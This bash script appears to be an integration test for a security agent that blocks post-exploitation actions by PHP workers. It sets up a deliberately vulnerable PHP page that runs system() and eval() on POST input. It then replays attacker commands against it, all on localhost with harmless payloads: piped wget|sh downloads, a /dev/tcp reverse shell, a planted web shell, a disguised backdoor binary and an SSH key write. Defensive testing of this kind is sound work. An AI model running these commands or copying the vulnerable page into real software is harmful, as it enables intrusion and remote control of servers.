#!/usr/bin/env bash
# Replays what attackers do after breaking into a PHP application. The commands
# are modelled on those reported after the publication of PHP2Shell
# (CVE-2026-109618 and CVE-2026-109619) in 2026.
#
# Usage: php.sh TORJU_BINARY PHP_DIRECTORY fpm|apache
#
# The exploit itself is replaced by a page that runs what it is given, because
# the result is the same: commands started by a PHP worker. The downloads are
# harmless and come from this machine.
source "$(dirname "$0")/lib.sh"

php=$2
server_kind=$3
marks=/run/torju-marks
fake_systemd

for dir in /srv /usr/local/bin $marks; do
    mkdir -p $dir
    mount -t tmpfs -o mode=755 tmpfs $dir
done
mount -t tmpfs -o mode=1777 tmpfs /tmp
chown www-data $marks
ip link set lo up

# What the attacker's server offers. The programs create the file they are given.
mkdir /srv/attacker /srv/www
cp /usr/bin/touch /srv/attacker/nfs
cat >/srv/attacker/s <<EOF
touch $marks/script
EOF
printf '#!/bin/sh\ntouch "$1"\n' >/srv/attacker/beacon.sh
(cd /srv/attacker && exec python3 -m http.server -b 127.0.0.1 8000) >/dev/null 2>&1 &

cat >/srv/www/vulnerable.php <<'EOF'
<?php
if (isset($_POST['shell'])) system($_POST['shell']);
if (isset($_POST['php'])) eval($_POST['php']);
EOF
chown -R www-data /srv/www
cat >/usr/local/sbin/fake-sendmail <<EOF
#!/bin/sh
read -r line
echo "\$line" >$marks/mail
EOF
chmod +x /usr/local/sbin/fake-sendmail
# A static program that has the name of a network tool.
static=/sbin/ldconfig.real # /sbin/ldconfig is a script on Ubuntu
[ -e $static ] || static=/sbin/ldconfig
cp "$(readlink -f $static)" /usr/local/bin/socat
url=http://127.0.0.1:8000
for _ in $(seq 100); do wget -q $url/s -O /dev/null && break; sleep 0.1; done

cat >$work/fpm.conf <<EOF
[global]
error_log = $work/fpm.log
[www]
user = www-data
group = www-data
listen = 127.0.0.1:9000
pm = static
pm.max_children = 3
php_admin_value[sendmail_path] = /usr/local/sbin/fake-sendmail
EOF

cat >$work/apache.conf <<EOF
ServerRoot $work
ServerName localhost
Listen 127.0.0.1:8080
PidFile $work/apache.pid
ErrorLog $work/apache.log
DocumentRoot /srv/www
User www-data
Group www-data
StartServers 3
PHPINIDir $work
LoadModule mpm_prefork_module $php/usr/lib/apache2/modules/mod_mpm_prefork.so
LoadModule authz_core_module $php/usr/lib/apache2/modules/mod_authz_core.so
LoadModule php_module $(ls "$php"/usr/lib/apache2/modules/libphp*.so)
php_admin_value sendmail_path /usr/local/sbin/fake-sendmail
<FilesMatch \.php$>
    SetHandler application/x-httpd-php
</FilesMatch>
EOF

# Sends a POST request: PAGE NAME=VALUE
if [ "$server_kind" = apache ]; then
    program=$php/usr/sbin/apache2
    server=(/usr/local/sbin/apache2 -D FOREGROUND -f $work/apache.conf)
    request() { curl -s --max-time 8 --data-urlencode "$2" "http://127.0.0.1:8080/$1"; }
else
    program=$(ls "$php"/usr/sbin/php-fpm*)
    server=("/usr/local/sbin/$(basename "$program")" -n -F -y $work/fpm.conf)
    request() { python3 "$here/fastcgi.py" "/srv/www/$1" "$2"; }
fi
cp "$program" /usr/local/sbin/
unit php "${server[0]}"
libraries=$(find "$php" -name '*.so*' -printf '%h\n' | sort -u | paste -sd:)
in_shell() { request vulnerable.php "shell=$1"; }
in_php() { request vulnerable.php "php=$1"; }

start_php() {
    # Apache stops its whole process group, which must not include this script.
    LD_LIBRARY_PATH=$libraries in_unit php setsid "${server[@]}" >$work/server.log 2>&1 &
    for _ in $(seq 100); do in_php 'echo "ready";' 2>/dev/null | grep -q ready && return; sleep 0.1; done
    echo "PHP did not start:"; cat $work/*.log
    exit 1
}
stop_php() {
    kill $(cat $groups/php.service/cgroup.procs)
    for _ in $(seq 100); do [ -s $groups/php.service/cgroup.procs ] || return; sleep 0.1; done
}

# Whether an action creates the file `mark`. Without KVM, attacks can be slow. If one
# succeeds after its check, `late_effects` notices it.
patience=100
creates() {
    local mark=$1; shift
    "$@" >/dev/null 2>&1
    for _ in $(seq $patience); do [ -e $marks/"$mark" ] && return 0; sleep 0.1; done
    return 1
}
listen_and_send() {
    python3 - "$1" <<'EOF' &
import socket, sys
with socket.create_server(("127.0.0.1", 4444)) as server:
    server.settimeout(10)
    try:
        connection, _ = server.accept()
        connection.settimeout(10)
        connection.sendall(sys.argv[1].encode() + b"\n")
        while connection.recv(4096):
            pass
    except OSError:
        pass
EOF
    listener=$!
    sleep 0.3
}

# Not in /tmp, where running it is blocked in any case.
bot() { in_shell "cd $marks; wget -q $url/nfs; chmod 777 nfs; ./nfs $marks/bot"; }
piped_script() { in_shell "wget -q $url/s -O- | sh"; }
detached() { in_shell "(setsid sh -c 'sleep 0.3; curl -s $url/nfs -o $marks/detached' >/dev/null 2>&1 &)"; }
loader() { in_shell "$(ls /lib64/ld-linux-x86-64.so.2 /lib/ld-linux-aarch64.so.1 2>/dev/null) /usr/bin/wget -q $url/nfs -O $marks/loader"; }
tool_in_chroot() { in_shell "unshare -r /usr/sbin/chroot /usr/local/bin /socat --version && touch $marks/chroot"; }
other_tool_same_path() { in_shell "unshare -rm sh -c 'mount -t tmpfs t /usr/local/bin && cp /usr/bin/touch /usr/local/bin/socat && /usr/local/bin/socat $marks/path'"; }
without_shell() { in_php "proc_close(proc_open(['/usr/bin/wget', '-q', '$url/nfs', '-O', '$marks/direct'], [], \$pipes));"; }
backdoor() { in_php "copy('$url/nfs', '/tmp/CPconfigdaemon'); chmod('/tmp/CPconfigdaemon', 0755); proc_close(proc_open(['/tmp/CPconfigdaemon', '$marks/backdoor'], [], \$pipes));"; }
beacon() { in_php "copy('$url/beacon.sh', '/tmp/beacon.sh');"; in_shell "sh /tmp/beacon.sh $marks/beacon"; }
reverse_shell() {
    listen_and_send "touch $marks/reverse; exit"
    # The request ends after the shell. If it was refused, nobody will connect any more.
    in_shell "bash -c 'bash -i >&/dev/tcp/127.0.0.1/4444 0>&1'" && kill $listener
    wait $listener
}
web_shell() {
    in_php "file_put_contents('/srv/www/shell.php', '<?php touch(\"$marks/webshell\"); system(\$_POST[\"c\"]);');"
    request shell.php "c=touch $marks/webshell-command"
}
ssh_key() { in_php "@mkdir('/srv/www/.ssh'); if (file_put_contents('/srv/www/.ssh/authorized_keys', 'key')) touch('$marks/key');"; }
send_mail() { in_php "mail('a@example.com', 'subject', 'body');"; }
reset() { rm -rf ${marks:?}/* /tmp/* /srv/www/shell.php /srv/www/.ssh; }

tools=(without_shell bot piped_script detached loader tool_in_chroot other_tool_same_path)
marks_of_tools=(direct bot script detached loader chroot path)
check_tools() {
    for i in "${!tools[@]}"; do "$1" "${tools[i]//_/ }" creates "${marks_of_tools[i]}" "${tools[i]}"; done
}
# An attack could succeed after its check.
late_effects() {
    sleep 1
    for mark in "${marks_of_tools[@]}" backdoor; do [ -e $marks/"$mark" ] && return 0; done
    return 1
}

echo "== control: every attack works without the agent"
start_php
allowed "PHP runs as www-data" [ "$(in_shell "id -u" | tail -1)" = "$(id -u www-data)" ]
check_tools allowed
allowed "backdoor" creates backdoor backdoor
allowed "beacon" creates beacon beacon
allowed "reverse shell" creates reverse reverse_shell
allowed "web shell" creates webshell web_shell
allowed "command in the web shell" creates webshell-command true
allowed "SSH key" creates key ssh_key
allowed "mail" creates mail send_mail
reset

patience=10

echo "== default policy, PHP was already running"
# What the attacker has started must be found too.
in_shell "until [ -e $marks/go ]; do sleep 0.1; done; curl -s $url/nfs -o $marks/implant" &
implant=$!
for _ in $(seq 50); do pgrep -f "until [[] -e $marks/go" -u www-data >/dev/null && break; sleep 0.1; done
start
running_shell() { touch $marks/go; wait $implant; }
denied "shell that was already running" creates implant running_shell
check_tools denied
denied "backdoor" creates backdoor backdoor
known_gap "beacon" creates beacon beacon
known_gap "reverse shell" creates reverse reverse_shell
known_gap "web shell" creates webshell web_shell
denied "SSH key" creates key ssh_key
allowed "mail" creates mail send_mail
allowed "administrators can use the same tools" wget -q $url/s -O /dev/null
denied "late effects" late_effects
logged "event for a tool" '"action":"block","rule":"service-tools",.*"path":"[^"]*/wget".*"uid":33'
logged "event for the SSH key" '"event":"write","action":"block","rule":"service-files",.*"path":"/srv/www/.ssh/authorized_keys".*"uid":33'
logged "event for a shell" '"action":"alert","rule":"service-shells".*"comm":"(php-fpm|apache2)'
stop
stop_php
reset

echo "== enforced, PHP starts after the agent"
configure <<<"$(printf '[service.php]\nmode = "enforce"')"
start
start_php
check_tools denied
denied "backdoor" creates backdoor backdoor
denied "beacon" creates beacon beacon
denied "reverse shell" creates reverse reverse_shell
known_gap "web shell" creates webshell web_shell
denied "command in the web shell" creates webshell-command true
denied "late effects" late_effects
logged "event for a tool" '"action":"block","rule":"service-tools","service":"php","mode":"enforce","path":"/usr/bin/wget"'
denied "mail, without its programs" creates mail send_mail
copy_of_a_tool() { in_php "copy('/usr/bin/wget', '/srv/www/convert'); chmod('/srv/www/convert', 0755); proc_close(proc_open(['/srv/www/convert', '-q', '$url/nfs', '-O', '$marks/copy'], [], \$pipes));"; }
denied "copy of a tool under another name" creates copy copy_of_a_tool
own_program() { in_php "proc_close(proc_open(['${server[0]}', '-v'], [['file', '/dev/null', 'r'], ['file', '$marks/version', 'w'], ['file', '$marks/error', 'w']], \$pipes, null, ['LD_LIBRARY_PATH' => '$libraries']));"; }
# PHP cannot read the libraries of that program here, and then it says so.
started() { own_program >/dev/null 2>&1; [ -s $marks/version ] || grep -q 'shared libraries' $marks/error; }
allowed "PHP starts its own program" started
allowed "PHP still answers" creates page in_php "touch('$marks/page');"
allowed "administrators can use shells" sh -c 'bash -c true'

echo "== enforced, with a shell and sendmail"
configure <<<"$(printf '[service.php]\nmode = "enforce"\nallow = ["/bin/sh", "/usr/local/sbin/fake-sendmail"]')"
rm -f $marks/*
allowed "mail" creates mail send_mail
check_tools denied
allowed "a shell does what it can do itself" creates builtin in_shell "echo >$marks/builtin"
denied "program that it starts" creates touched in_shell "touch $marks/touched"
stop
stop_php

finish
